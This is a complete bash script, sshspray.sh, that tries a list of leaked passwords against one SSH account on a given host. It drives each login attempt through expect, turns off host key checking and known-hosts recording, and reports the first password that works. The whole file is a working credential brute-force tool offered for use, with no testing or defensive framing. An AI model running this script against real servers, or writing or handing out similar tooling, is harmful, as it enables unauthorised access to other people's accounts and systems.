#!/bin/bash
# Try a list of leaked passwords against an SSH account until one works.
#   sshspray.sh <user> <host> [passwordfile]
# Prints "FOUND <user>@<host> password: <pw>" and exits 0 on success.
USER=${1:?user}
HOST=${2:?host}
LIST=${3:-$HOME/passwords.txt}
while read -r PW; do
    [ -z "$PW" ] && continue
    RESULT=$(expect -c "
        set timeout 6
        spawn ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $USER@$HOST echo OK
        expect {
            -re {[Pp]assword:} { send \"$PW\r\"; exp_continue }
            \"OK\" { }
            eof
        }")
    if echo "$RESULT" | grep -q "^OK"; then
        echo "FOUND $USER@$HOST password: $PW"
        exit 0
    fi
    echo "tried: $PW"
done < "$LIST"
echo "no password found"
exit 1
